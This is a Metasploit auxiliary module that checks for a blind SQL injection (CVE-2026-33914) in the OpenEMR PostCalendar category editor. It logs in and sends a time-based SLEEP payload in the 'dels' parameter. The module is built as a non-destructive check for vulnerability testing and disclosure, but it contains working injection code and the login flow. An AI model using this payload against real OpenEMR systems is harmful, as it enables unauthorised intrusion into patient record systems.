##
# This module requires Metasploit: https://metasploit.com/download
# Current source: https://github.com/rapid7/metasploit-framework
##

class MetasploitModule < Msf::Auxiliary
  include Msf::Exploit::Remote::HttpClient
  include Msf::Auxiliary::Report

  def initialize(info = {})
    super(
      update_info(
        info,
        'Name' => 'OpenEMR prior to 8.0.0.3 PostCalendar categoriesUpdate Blind SQL Injection',
        'Description' => %q{
          Blind SQL injection (CWE-89) in the OpenEMR PostCalendar module prior to 8.0.0.3. The
          administrative category editor postcalendar_admin_categoriesUpdate()
          (interface/main/calendar/modules/PostCalendar/pnadmin.php) reads the "dels" request
          parameter via pnVarCleanFromInput() - which strips HTML tags but performs NO SQL escaping -
          and interpolates it directly into a raw DELETE statement:
          "DELETE FROM <prefix>_postcalendar_categories WHERE pc_catid IN ($dels)", executed through
          Doctrine DBAL. An authenticated user with the admin/calendar ACL can therefore inject
          arbitrary SQL. This module confirms the flaw benignly and non-destructively with a
          time-based probe: dels=(SELECT SLEEP(N)) resolves to "IN (0)" (deletes nothing) while
          executing SLEEP, delaying the response, whereas dels=0 returns promptly. A response-time
          delta above the threshold confirms the injection. No category rows are deleted (the IN
          value evaluates to 0). The 8.0.0.3 fix (commit 1b851fc) casts each dels token with intval.
        },
        'Author' => ['AMENDER', 'Rezwanul Haque'],
        'License' => MSF_LICENSE,
        'References' => [['CVE', '2026-33914'], ['URL', 'https://github.com/openemr/openemr/commit/1b851fc9af84f181ad7a84210a168d0d568cd442']],
        'DisclosureDate' => '2026-03-24',
        'Notes' => {
          'Stability' => [CRASH_SAFE],
          'Reliability' => [REPEATABLE_SESSION],
          'SideEffects' => [IOC_IN_LOGS]
        }
      )
    )

    register_options(
      [
        OptString.new('TARGETURI', [true, 'The base path to OpenEMR', '/']),
        OptString.new('USERNAME', [true, 'OpenEMR username with admin/calendar ACL', 'admin']),
        OptString.new('PASSWORD', [true, 'OpenEMR password', '']),
        OptString.new('SITE', [true, 'OpenEMR site ID', 'default']),
        OptInt.new('SLEEP', [true, 'Seconds for the SLEEP() probe (per matched row)', 2])
      ]
    )
  end

  def timed(cookie, dels)
    t0 = Time.now.to_f
    res = send_request_cgi({
      'method' => 'POST',
      'uri' => normalize_uri(datastore['TARGETURI'], 'interface', 'main', 'calendar', 'index.php'),
      'cookie' => cookie,
      'vars_get' => { 'module' => 'PostCalendar', 'func' => 'categoriesUpdate', 'type' => 'admin', 'site' => datastore['SITE'] },
      'vars_post' => { 'dels' => dels }
    }, 120)
    [Time.now.to_f - t0, res ? res.code : nil]
  end

  def run
    cookie = do_login
    return if cookie.nil?

    n = datastore['SLEEP'].to_i
    base_t, base_c = timed(cookie, '0')
    inj_t, inj_c = timed(cookie, "(SELECT SLEEP(#{n}))")
    if base_c.nil? || inj_c.nil?
      print_error('No response from calendar/index.php (categoriesUpdate)')
      return
    end

    print_status("benign dels=0        -> HTTP #{base_c} in #{base_t.round(2)}s")
    print_status("inj dels=(SELECT SLEEP(#{n})) -> HTTP #{inj_c} in #{inj_t.round(2)}s")

    if inj_t - base_t >= (n - 0.5) && base_t < (n)
      print_good("CVE-2026-33914 confirmed - the PostCalendar categoriesUpdate 'dels' parameter is " \
                 "injected into a raw DELETE (IN (#{inj_t.round(1)}s SLEEP delay vs #{base_t.round(1)}s " \
                 "baseline)). Blind SQL injection; no rows deleted (IN value evaluated to 0).")
      report_vuln(host: rhost, port: rport, name: name, refs: references,
                  info: 'PostCalendar categoriesUpdate dels blind SQL injection (time-based)')
    else
      print_error('Not confirmed (no time delta - parameter sanitized/patched, or module not reachable)')
    end
  end

  def do_login
    site = datastore['SITE']
    print_status("Authenticating as #{datastore['USERNAME']}...")
    res = send_request_cgi('method' => 'GET',
                           'uri' => normalize_uri(datastore['TARGETURI'], 'interface', 'login', 'login.php'),
                           'vars_get' => { 'site' => site })
    cookie = res ? res.get_cookies : ''
    res = send_request_cgi(
      'method' => 'POST',
      'uri' => normalize_uri(datastore['TARGETURI'], 'interface', 'main', 'main_screen.php'),
      'cookie' => cookie,
      'vars_get' => { 'auth' => 'login', 'site' => site },
      'vars_post' => {
        'new_login_session_management' => '1', 'authProvider' => 'Default',
        'authUser' => datastore['USERNAME'], 'clearPass' => datastore['PASSWORD'],
        'languageChoice' => '1'
      }
    )
    unless res
      print_error('No response from login')
      return nil
    end
    loc = res.headers['Location'].to_s
    unless loc.include?('token_main')
      print_error('Login failed (no token_main redirect)')
      return nil
    end
    nc = res.get_cookies
    cookie = nc unless nc.to_s.empty?
    fin = loc.start_with?('http') ? URI.parse(loc).request_uri : loc
    res = send_request_cgi('method' => 'GET', 'uri' => fin, 'cookie' => cookie)
    if res
      nc = res.get_cookies
      cookie = nc unless nc.to_s.empty?
    end
    print_good('Authentication successful')
    cookie
  end
end
